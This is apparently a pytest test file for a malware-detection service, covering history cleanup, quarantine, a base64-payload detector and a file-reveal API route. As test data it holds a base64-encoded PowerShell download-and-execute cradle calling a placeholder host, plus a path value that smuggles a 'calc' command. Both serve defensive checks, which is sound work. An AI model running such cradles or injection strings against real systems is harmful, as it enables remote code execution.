"""History cleanup: records of files that no longer exist are removed only on request."""
from __future__ import annotations

import time

import pytest

from aegis.service import AegisCore


@pytest.fixture
def core(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("AEGIS_NO_TOAST", "1")
    c = AegisCore()
    yield c
    c.close()


def det(core, path, action="reported"):
    return core.db.execute("INSERT INTO detections(path,sha256,verdict,score,threat_name,action,ts,source)"
                           " VALUES(?,?,?,?,?,?,?,?)", (str(path), "a" * 64, "suspicious", 50, "T", action,
                                                        time.time(), "test")).lastrowid


def test_counts_first_then_removes_only_missing(core, tmp_path):
    live = tmp_path / "live.exe"
    live.write_bytes(b"x")
    keep = det(core, live)
    gone = det(core, tmp_path / "gone" / "old.exe")
    handled = det(core, tmp_path / "gone" / "h.exe", action="ignored")
    dry = core.cleanup_history()
    assert dry == {"applied": False, "counts": {"detections_missing": 1, "detections_resolved": 0,
                                                "quarantine": 0, "incidents": 0}}
    assert core.detection_row(gone) is not None  # a dry run changes nothing
    core.cleanup_history(apply=True)
    assert core.detection_row(gone) is None and core.detection_row(keep) is not None
    assert core.detection_row(handled) is not None
    core.cleanup_history(missing=False, resolved=True, apply=True)
    assert core.detection_row(handled) is None and core.detection_row(keep) is not None


def test_incidents_never_drop_a_contained_program(core, tmp_path):
    if not hasattr(core, "containment"):
        pytest.skip("containment plugin not loaded")
    ins = "INSERT INTO behavior_incidents(ts,updated,app,path,state,contained) VALUES(?,?,?,?,?,?)"
    now = time.time()
    contained = core.db.execute(ins, (now, now, "x", str(tmp_path / "nope.exe"), "contained", 1)).lastrowid
    allowed = core.db.execute(ins, (now, now, "y", str(tmp_path / "y.exe"), "allowed", 0)).lastrowid
    gone_open = core.db.execute(ins, (now, now, "z", str(tmp_path / "z.exe"), "open", 0)).lastrowid
    out = core.cleanup_history(missing=False, incidents=True, apply=True)
    assert out["counts"]["incidents"] == 2
    ids = {r["id"] for r in core.db.query("SELECT id FROM behavior_incidents")}
    assert contained in ids and allowed not in ids and gone_open not in ids


def test_route_validates_and_dry_runs(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from aegis.api.app import create_app
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("AEGIS_NO_TOAST", "1")
    c = AegisCore()
    try:
        tok = "t" * 43
        ui = tmp_path / "ui"
        ui.mkdir()
        (ui / "index.html").write_text("<html></html>")
        cl = TestClient(create_app(c, tok, ui), base_url="http://127.0.0.1", headers={"Authorization": f"Bearer {tok}"})
        det(c, tmp_path / "missing.exe")
        r = cl.post("/api/maintenance/cleanup", json={})
        assert r.status_code == 200 and r.json()["counts"]["detections_missing"] == 1
        assert cl.post("/api/maintenance/cleanup", json={"apply": "yes"}).status_code == 422
    finally:
        c.close()


def test_quarantine_skips_excluded_and_closes_missing(core, tmp_path):
    proj = tmp_path / "myplugin"
    proj.mkdir()
    f = proj / "index.js"
    f.write_text("console.log(1)")
    d1 = det(core, f)
    core.add_exclusion("path", str(proj))
    assert core.detection_row(d1)["action"] == "excluded"  # settled when the exclusion was added
    core.db.execute("UPDATE detections SET action='reported' WHERE id=?", (d1,))
    out = core.quarantine_detection(d1)
    assert out["skipped"] == "excluded" and f.exists() and core.detection_row(d1)["action"] == "excluded"
    d2 = det(core, tmp_path / "deleted" / "x.exe")
    out = core.quarantine_detection(d2)
    assert out["skipped"] == "missing" and out["status"] == "gone"
    assert core.count_open_detections() == 0


def test_close_missing_only_touches_given_ids(core, tmp_path):
    a, b = det(core, tmp_path / "a.exe"), det(core, tmp_path / "b.exe")
    assert core.close_missing([a]) == [a]
    assert core.detection_row(b)["action"] == "reported"
    assert core.close_missing() == [b]


def test_media_data_uris_and_lookup_tables_are_not_payloads():
    import base64
    import os as _os
    from aegis.engine.features import _count_b64_blobs
    img = base64.b64encode(_os.urandom(900))
    bundle = b'x("img",{src:"data:image/svg+xml;base64,' + img + b'"});var t="' + b"s2lat4uau1uav3maw3way4uaz2lbk2" * 10 + b'";'
    assert _count_b64_blobs(bundle) == 0
    payload = b"$p='" + base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://x/y')".encode("utf-16-le") * 3) + b"'"
    assert _count_b64_blobs(payload) == 1
    assert _count_b64_blobs(b'var e="data:application/octet-stream;base64,' + img + b'"') == 1


def test_reveal_route_validates(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from aegis.api.app import create_app
    import aegis.api.app as appmod
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("AEGIS_NO_TOAST", "1")
    launched = []
    monkeypatch.setattr("subprocess.Popen", lambda cmd, *a, **k: launched.append(cmd))
    c = AegisCore()
    try:
        tok = "t" * 43
        ui = tmp_path / "ui"
        ui.mkdir()
        (ui / "index.html").write_text("<html></html>")
        cl = TestClient(create_app(c, tok, ui), base_url="http://127.0.0.1", headers={"Authorization": f"Bearer {tok}"})
        f = tmp_path / "a b.txt"
        f.write_text("x")
        r = cl.post("/api/files/reveal", json={"path": str(f)}).json()
        assert r["selected"] is True
        r = cl.post("/api/files/reveal", json={"path": str(tmp_path / "gone" / "deeper" / "z.exe")}).json()
        assert r["exact"] is False and r["opened"] == str(tmp_path)
        assert cl.post("/api/files/reveal", json={"path": 'C:\\x" & calc'}).status_code == 422
        assert cl.post("/api/files/reveal", json={"path": "relative\\p"}).status_code == 422
        r = cl.get("/api/detections").json()
        assert "open_total" in r
    finally:
        c.close()
